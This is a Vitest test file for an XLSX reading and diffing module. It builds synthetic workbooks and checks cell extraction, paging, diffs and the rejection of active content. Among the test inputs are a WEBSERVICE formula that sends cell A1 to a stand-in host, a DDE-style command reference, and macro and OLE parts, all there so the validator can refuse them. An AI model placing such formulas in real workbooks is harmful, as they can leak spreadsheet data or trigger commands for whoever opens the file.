import { readFile } from 'node:fs/promises'
import { DOMParser, XMLSerializer } from '@xmldom/xmldom'
import { afterEach, beforeEach, expect, it, vi } from 'vitest'
import * as XLSX from 'xlsx'
import { XLSX_DIFF_BYTES, XLSX_PAGE_CELLS, XLSX_READ_PART_BYTES, fileJsonString, type XlsxReadQuery } from '../../packages/protocol/file'
import { xlsxBounds } from '../../packages/protocol/xlsx-address'
import { xlsx } from './xlsx'
import { zipParts } from './test-zip'
import { OfficeZip } from './zip'

const oo = 'http://schemas.openxmlformats.org'
const s = oo + '/spreadsheetml/2006/main'
const r = oo + '/officeDocument/2006/relationships'
const rel = (id: string, kind: string, target: string, extra = '') => '<Relationship Id="' + id + '" Type="' + r + '/' + kind + '" Target="' + target + '"' + extra + '/>'
const rels = (...values: string[]) => '<Relationships xmlns="' + oo + '/package/2006/relationships">' + values.join('') + '</Relationships>'
const type = (path: string, kind: string) => '<Override PartName="/' + path + '" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.' + kind + '+xml"/>'
const worksheet = (rows: string, after = '') => '<worksheet xmlns="' + s + '"><dimension ref="A1:D3"/><sheetData>' + rows + '</sheetData>' + after + '</worksheet>'
function template(rows: string, chain = false): Record<string, string> {
  return {
    '[Content_Types].xml': '<Types xmlns="' + oo + '/package/2006/content-types">' + type('xl/book.xml', 'sheet.main') +
      type('xl/data/s.xml', 'worksheet') + type('xl/data/empty.xml', 'worksheet') + type('xl/strings.xml', 'sharedStrings') +
      (chain ? type('xl/calcChain.xml', 'calcChain') : '') + '</Types>',
    '_rels/.rels': rels(rel('a', 'officeDocument', 'xl/book.xml')),
    'xl/_rels/book.xml.rels': rels(rel('s', 'worksheet', 'data/s.xml'), rel('t', 'sharedStrings', 'strings.xml'),
      rel('e', 'worksheet', 'data/empty.xml'), ...(chain ? [rel('c', 'calcChain', 'calcChain.xml')] : [])),
    'xl/book.xml': '<workbook xmlns="' + s + '" xmlns:r="' + r + '">' +
      '<sheets><sheet name="Dados!" sheetId="1" r:id="s"/><sheet name="Vazia" sheetId="2" r:id="e"/></sheets>' +
      '<calcPr calcId="191029"/></workbook>',
    'xl/data/s.xml': worksheet(rows),
    'xl/data/empty.xml': '<worksheet xmlns="' + s + '"><sheetData/></worksheet>',
    'xl/strings.xml': '<sst xmlns="' + s + '"><si><r><t xml:space="preserve">A </t></r><r><t>B_x0021_</t></r><rPh sb="0" eb="1"><t>ignore</t></rPh></si></sst>',
    ...(chain ? { 'xl/calcChain.xml': '<calcChain xmlns="' + s + '"><c r="B1" i="1"/></calcChain>' } : {})
  }
}
const rows = '<row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1"><f t="shared" si="0" ref="B1:B2">SUM(A1,$A$1,A$2,A:A,1:1)&amp;"A1"</f><v>0</v></c>' +
  '<c r="C1" t="inlineStr"><is><t>texto</t></is></c><c r="D1" t="str"><f>""</f><v/></c></row>' +
  '<row r="2"><c r="B2"><f t="shared" si="0"/></c><c r="C2" t="b"><v>0</v></c><c r="D2" t="e"><v>#DIV/0!</v></c></row>'

async function extract(bytes: Uint8Array<ArrayBuffer>, base?: Uint8Array<ArrayBuffer>, validationOnly = false, query?: XlsxReadQuery) {
  let pending = ''
  const values = []
  for await (const unit of xlsx(bytes, base, validationOnly, query)) {
    pending += unit.text
    if (unit.end) {
      values.push(JSON.parse(pending))
      pending = ''
    }
  }
  return values
}

const read = (bytes: Uint8Array<ArrayBuffer>, sheet: string, range: string, limit = 20) =>
  extract(bytes, undefined, false, { sheet, range, ...xlsxBounds(range)!.start, limit })

function sheetJsFile(values: Array<Array<string | number>>) {
  const book = XLSX.utils.book_new()
  XLSX.utils.book_append_sheet(book, XLSX.utils.aoa_to_sheet(values), 'Exportado')
  XLSX.utils.book_append_sheet(book, XLSX.utils.aoa_to_sheet([[7]]), 'Resumo')
  return Uint8Array.from(XLSX.write(book, { type: 'buffer', bookType: 'xlsx', bookSST: true }) as Buffer)
}

beforeEach(() => { vi.stubGlobal('DOMParser', DOMParser); vi.stubGlobal('XMLSerializer', XMLSerializer) })
afterEach(() => vi.unstubAllGlobals())

it('reads sheet names and dimensions, string tables, inline text and formula caches independently', async () => {
  const bytes = zipParts(template(rows))
  const [sheet, empty] = await extract(bytes)
  const [, a1, b1, c1, d1, b2, c2, d2] = await read(bytes, 'Dados!', 'A1:D2')
  expect(sheet).toEqual({ name: 'Dados!', dimension: 'A1:D3', rows: 3, columns: 4 })
  expect(a1).toMatchObject({ cell: 'A1', formula: null, savedValue: { type: 'string', text: 'A B!' }, state: 'value' })
  expect(b1).toMatchObject({ cell: 'B1', formula: { kind: 'shared', text: 'SUM(A1,$A$1,A$2,A:A,1:1)&"A1"', origin: 'B1' },
    savedValue: { type: 'number', text: '0' }, state: 'formula_cached' })
  expect(c1.savedValue).toEqual({ type: 'string', text: 'texto' })
  expect(d1).toMatchObject({ state: 'formula_cached', savedValue: { type: 'string', text: '' } })
  expect(b2).toMatchObject({ cell: 'B2', formula: { kind: 'shared', text: 'SUM(A2,$A$1,A$2,A:A,2:2)&"A1"', origin: 'B1' },
    savedValue: null, state: 'formula_without_cached_value' })
  expect(c2.savedValue).toEqual({ type: 'boolean', text: '0' })
  expect(d2.savedValue).toEqual({ type: 'error', text: '#DIV/0!' })
  await expect(read(bytes, 'Dados!', 'B2')).resolves.toMatchObject([expect.any(Object), b2])
  expect(empty).toEqual({ name: 'Vazia', dimension: null, rows: 0, columns: 0 })
  await expect(extract(bytes, undefined, true)).resolves.toEqual([])
})

it('opens a SheetJS 0.20.3 export with an unused XLSB default and reads its real shared string', async () => {
  expect(XLSX.version).toBe('0.20.3')
  const bytes = sheetJsFile([['Produto', 12]])
  const zip = new OfficeZip(bytes)
  const types = new TextDecoder().decode(await zip.xml('[Content_Types].xml'))
  expect(types).toContain('application/vnd.ms-excel.sheet.binary.macroEnabled.main')
  expect([...zip.names()].some(name => /\.bin$/i.test(name))).toBe(false)
  for (const path of ['docProps/core.xml', 'xl/theme/theme1.xml', 'xl/styles.xml', 'xl/sharedStrings.xml', 'xl/metadata.xml'])
    expect(zip.has(path)).toBe(true)
  await expect(extract(bytes, undefined, true)).resolves.toEqual([])
  await expect(read(bytes, 'Exportado', 'A1')).resolves.toMatchObject([
    { name: 'Exportado' }, { cell: 'A1', savedValue: { type: 'string', text: 'Produto' } }
  ])
  const parts = Object.fromEntries(await Promise.all([...zip.names()].map(async name => [name, await zip.xml(name)] as const)))
  await expect(extract(zipParts({ ...parts, 'xl/binary.bin': 'actual binary part' }), undefined, true)).rejects.toThrow('file_active_content')
  await expect(extract(zipParts({ ...parts, 'xl/vbaProject.bin': 'macro' }), undefined, true)).rejects.toThrow('file_active_content')
})

it('accepts ordinary office ancillary parts and retains the baseline comparison when editing a cell', async () => {
  const book = template(rows, true)
  const drawing = 'http://schemas.openxmlformats.org/drawingml/2006/'
  const extensions: Record<string, [string, string]> = {
    'docProps/app.xml': ['extended-properties', '<Properties/>'],
    'xl/theme/theme1.xml': ['theme', '<theme/>'],
    'xl/styles.xml': ['spreadsheetml.styles', '<styleSheet xmlns="' + s + '"/>'],
    'xl/metadata.xml': ['spreadsheetml.sheetMetadata', '<metadata xmlns="' + s + '"/>'],
    'xl/drawings/drawing1.xml': ['drawing', '<xdr:wsDr xmlns:xdr="' + drawing + 'spreadsheetDrawing" xmlns:a="' + drawing + 'main" xmlns:c="' +
      drawing + 'chart" xmlns:r="' + r + '"><xdr:oneCellAnchor><xdr:graphicFrame><a:graphic><a:graphicData uri="' + drawing +
      'chart"><c:chart r:id="chart"/></a:graphicData></a:graphic></xdr:graphicFrame><xdr:clientData/></xdr:oneCellAnchor></xdr:wsDr>'],
    'xl/charts/chart1.xml': ['drawingml.chart', '<chartSpace xmlns="' + drawing + 'chart"><chart><plotArea/></chart></chartSpace>'],
    'xl/tables/table1.xml': ['spreadsheetml.table', '<table xmlns="' + s + '" id="1" name="Tabela1" displayName="Tabela1" ref="A1:B2"/>'],
    'xl/comments1.xml': ['spreadsheetml.comments', '<comments xmlns="' + s + '"><authors/><commentList/></comments>']
  }
  book['_rels/.rels'] = rels(rel('a', 'officeDocument', 'xl/book.xml'), rel('properties', 'extended-properties', 'docProps/app.xml'))
  for (const [path, [kind, body]] of Object.entries(extensions)) {
    book[path] = body
    book['[Content_Types].xml'] = book['[Content_Types].xml'].replace('</Types>',
      '<Override PartName="/' + path + '" ContentType="application/vnd.openxmlformats-officedocument.' + kind + '+xml"/></Types>')
  }
  book['xl/_rels/book.xml.rels'] = book['xl/_rels/book.xml.rels'].replace('</Relationships>',
    rel('metadata', 'sheetMetadata', 'metadata.xml') + rel('theme', 'theme', 'theme/theme1.xml') + rel('styles', 'styles', 'styles.xml') + '</Relationships>')
  book['xl/data/_rels/s.xml.rels'] = rels(rel('drawing', 'drawing', '../drawings/drawing1.xml'),
    rel('table', 'table', '../tables/table1.xml'), rel('comments', 'comments', '../comments1.xml'))
  book['xl/data/s.xml'] = worksheet(rows, '<drawing xmlns:r="' + r + '" r:id="drawing"/>' +
    '<tableParts count="1" xmlns:r="' + r + '"><tablePart r:id="table"/></tableParts>')
  book['xl/drawings/_rels/drawing1.xml.rels'] = rels(rel('chart', 'chart', '../charts/chart1.xml'))
  const bytes = zipParts(book)
  await expect(extract(bytes, undefined, true)).resolves.toEqual([])
  await expect(read(bytes, 'Dados!', 'A1')).resolves.toMatchObject([expect.any(Object), { savedValue: { text: 'A B!' } }])
  const edited = { ...book, 'xl/data/s.xml': book['xl/data/s.xml'].replace('texto', 'texto revisado') }
  await expect(extract(zipParts(edited), bytes)).resolves.toMatchObject([{ total: 1, changes: [{ cell: 'C1' }] }])
})

it('validates and reads a SheetJS workbook beyond 100,000 cells by selected sheet and page', async () => {
  const length = 100_050
  const bytes = sheetJsFile(Array.from({ length }, (_, index) => [index + 1]))
  await expect(extract(bytes, undefined, true)).resolves.toEqual([])
  await expect(extract(bytes)).resolves.toMatchObject([
    { name: 'Exportado', rows: length, columns: 1 }, { name: 'Resumo', rows: 1, columns: 1 }
  ])
  await expect(read(bytes, 'Exportado', 'A100049:A100050', 1)).resolves.toMatchObject([
    { name: 'Exportado' }, { cell: 'A100049', savedValue: { text: '100049' } }
  ])
  await expect(read(bytes, 'Resumo', 'A1')).resolves.toMatchObject([expect.any(Object), { cell: 'A1', savedValue: { text: '7' } }])
}, 20000)

it('validates a sheet above the CLI part limit, preserving other sheets and the protected state', async () => {
  const padded = '<!--' + ' '.repeat(1017) + '-->'
  const sheet = '<worksheet xmlns="' + s + '">' + padded.repeat(XLSX_READ_PART_BYTES / 1024 + 1) +
    '<sheetData><row r="71"><c><v>7</v></c></row></sheetData>'
  const files = template(rows)
  files['xl/data/empty.xml'] = sheet + '</worksheet>'
  const bytes = zipParts(files)
  await expect(extract(bytes, undefined, true)).resolves.toEqual([])
  await expect(extract(bytes)).resolves.toMatchObject([expect.any(Object), { name: 'Vazia', dimension: 'A71' }])
  await expect(read(bytes, 'Vazia', 'A71')).rejects.toThrow('file_xlsx_part_limit')
  await expect(read(bytes, 'Dados!', 'A1')).resolves.toMatchObject([expect.any(Object), { cell: 'A1' }])
  files['xl/data/empty.xml'] = sheet + '<sheetProtection sheet="1"/></worksheet>'
  await expect(extract(zipParts(files), undefined, true)).rejects.toThrow('file_protected_document')
}, 20000)

it('stops the isolated range at the next coordinate for a wide row', async () => {
  const count = XLSX_PAGE_CELLS + 1
  const bytes = zipParts(template('<row r="1">' + '<c><v>1</v></c>'.repeat(count) + '</row>'))
  const [info, ...page] = await read(bytes, 'Dados!', 'A1:ZZ1', 1)
  expect(info.name).toBe('Dados!')
  expect(page).toHaveLength(count)
  const nextCell = page.at(-1).nextCell
  expect(xlsxBounds(nextCell)?.start.column).toBe(count)
  const resumed = await extract(bytes, undefined, false, { sheet: 'Dados!', range: 'A1:ZZ1', row: 1, column: count, limit: 1 })
  expect(resumed.slice(1)).toMatchObject([{ cell: nextCell, savedValue: { text: '1' } }])
})

it('reports before and after cells and allows complete calcChain removal plus fullCalcOnLoad', async () => {
  const old = template(rows, true)
  const next = template(rows.replace('SUM(A1,$A$1,A$2,A:A,1:1)&amp;"A1"</f><v>0</v>', 'A1+10</f>')
    .replace('<c r="C2" t="b"><v>0</v></c>', ''))
  next['xl/book.xml'] = next['xl/book.xml'].replace('calcId=', 'fullCalcOnLoad="1" calcId=')
  const [diff] = await extract(zipParts(next), zipParts(old))
  expect(diff).toMatchObject({ total: 3, truncated: false, changes: [
    { sheet: 'Dados!', cell: 'B1', before: { savedValue: { text: '0' } }, after: { formula: { text: 'A1+10' }, savedValue: null }, recalculateOnOpen: true },
    { cell: 'B2', after: { formula: { text: 'A2+10' } }, recalculateOnOpen: true },
    { cell: 'C2', before: { savedValue: { type: 'boolean' } }, after: null, recalculateOnOpen: false }
  ] })
})

it.each([
  ['connections', 'xl/connections.xml', '<connections/>'],
  ['external links', 'xl/externalLinks/externalLink1.xml', '<externalLink/>'],
  ['OLE embeddings', 'xl/embeddings/oleObject1.bin', 'embedded'],
  ['macros', 'xl/vbaProject.bin', 'macro'],
  ['auxiliary external relationships', 'xl/drawings/_rels/a.xml.rels', rels(rel('external', 'hyperlink', 'https://example.invalid', ' TargetMode="External"'))]
])('rejects new %s parts against the base', async (_label, path, value) => {
  const base = template(rows)
  await expect(extract(zipParts({ ...base, [path]: value }), zipParts(base))).rejects.toThrow('file_active_content')
})

it.each(['WEBSERVICE("https://example.invalid")', '[1]Sheet!A1', "'dde'|'command'!A1", 'UnknownAddin(1)'])(
  'rejects newly introduced active or unsupported expressions', async (formula) => {
    const next = template('<row r="1"><c r="A1"><f>' + formula + '</f></c></row>')
    await expect(extract(zipParts(next), zipParts(template(rows)))).rejects.toThrow('file_active_content')
  })

it.each(['WEBSERVICE("https://example.invalid/?q="&amp;A1)', '[1]Sheet!A1', 'UnknownAddin(A1)'])(
  'does not recalculate an unchanged unsafe formula when only its inputs were edited', async formula => {
    const input = '<row r="1"><c r="A1"><v>1</v></c><c r="B1"><f>' + formula + '</f><v>0</v></c></row>'
    const base = zipParts(template(input))
    const candidate = template(input.replace('<v>1</v>', '<v>2</v>'))
    await expect(extract(zipParts(candidate), base)).resolves.toMatchObject([{ total: 1 }])
    for (const flag of ['fullCalcOnLoad="1"', 'forceFullCalc=" true "']) {
      const changed = { ...candidate, 'xl/book.xml': candidate['xl/book.xml'].replace('calcId=', flag + ' calcId=') }
      await expect(extract(zipParts(changed), base)).rejects.toThrow('file_active_content')
    }
    const withChain = zipParts(template(input, true))
    await expect(extract(zipParts(candidate), withChain)).rejects.toThrow('file_active_content')
  })

it('keeps pre-existing unchanged auxiliary links and refuses new worksheet active markup', async () => {
  const link = { 'xl/data/_rels/s.xml.rels': rels(rel('external', 'hyperlink', 'https://example.invalid', ' TargetMode="External"')) }
  const base = zipParts({ ...template(rows), ...link })
  await expect(extract(zipParts({ ...template(rows.replace('texto', 'alterado')), ...link }), base)).resolves.toMatchObject([{ total: 1 }])
  const next: Record<string, string> = { ...template(rows), ...link }
  next['xl/data/s.xml'] = worksheet(rows, '<oleObjects/>')
  await expect(extract(zipParts(next), base)).rejects.toThrow('file_active_content')
})

it('rejects protected and encrypted files and caps the number of diff entries', async () => {
  const protectedSheet = template(rows)
  protectedSheet['xl/data/s.xml'] = worksheet(rows, '<sheetProtection sheet="1"/>')
  await expect(extract(zipParts(protectedSheet))).rejects.toThrow('file_protected_document')
  await expect(extract(Uint8Array.of(0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1))).rejects.toThrow('file_password_required')
  const changed = Array.from({ length: 110 }, (_, index) => '<row r="' + (index + 4) + '"><c><v>1</v></c></row>').join('')
  const [diff] = await extract(zipParts(template(rows + changed)), zipParts(template(rows)))
  expect(diff).toMatchObject({ total: 110, truncated: true })
  expect(diff.changes).toHaveLength(100)
  const wide = '<row r="4"><c t="inlineStr"><is><t>' + '\u202e'.repeat(9000) + '</t></is></c></row>'
  const [bounded] = await extract(zipParts(template(rows + wide)), zipParts(template(rows)))
  expect(bounded).toEqual({ total: 1, truncated: true, changes: [] })
  expect(Buffer.byteLength(fileJsonString(bounded))).toBeLessThanOrEqual(XLSX_DIFF_BYTES)
})

it.runIf(process.env.STCORE_TEST_XLSX_COPY === '1')('reads and proposes an isolated cell change against the real workbook copy in .cache', async () => {
  const bytes = Uint8Array.from(await readFile('.cache/arquivo-f6/real.xlsx'))
  const parsed = await extract(bytes)
  expect(parsed[0]).toMatchObject({ name: expect.any(String), dimension: expect.any(String) })
  expect((await read(bytes, parsed[0].name, 'A1:Z20')).some(unit => unit.cell && unit.savedValue)).toBe(true)
  const archive = new OfficeZip(bytes)
  const parts = Object.fromEntries(await Promise.all([...archive.names()].map(async name => [name, await archive.xml(name)] as const)))
  const path = 'xl/worksheets/sheet1.xml'
  const sheet = new TextDecoder().decode(parts[path])
  const numeric = /<c r="([A-Z]+\d+)"(?: s="\d+")?(?: t="n")?><v>(-?\d+(?:\.\d+)?)<\/v><\/c>/.exec(sheet)
  if (!numeric) throw new Error('expected a plain numeric cell in local test copy')
  const change = numeric[0].replace('<v>' + numeric[2] + '</v>', '<v>123456789</v>')
  const [diff] = await extract(zipParts({ ...parts, [path]: sheet.replace(numeric[0], change) }), bytes)
  expect(diff).toMatchObject({ total: 1, changes: [{ cell: numeric[1], after: { savedValue: { text: '123456789' } } }] })
})
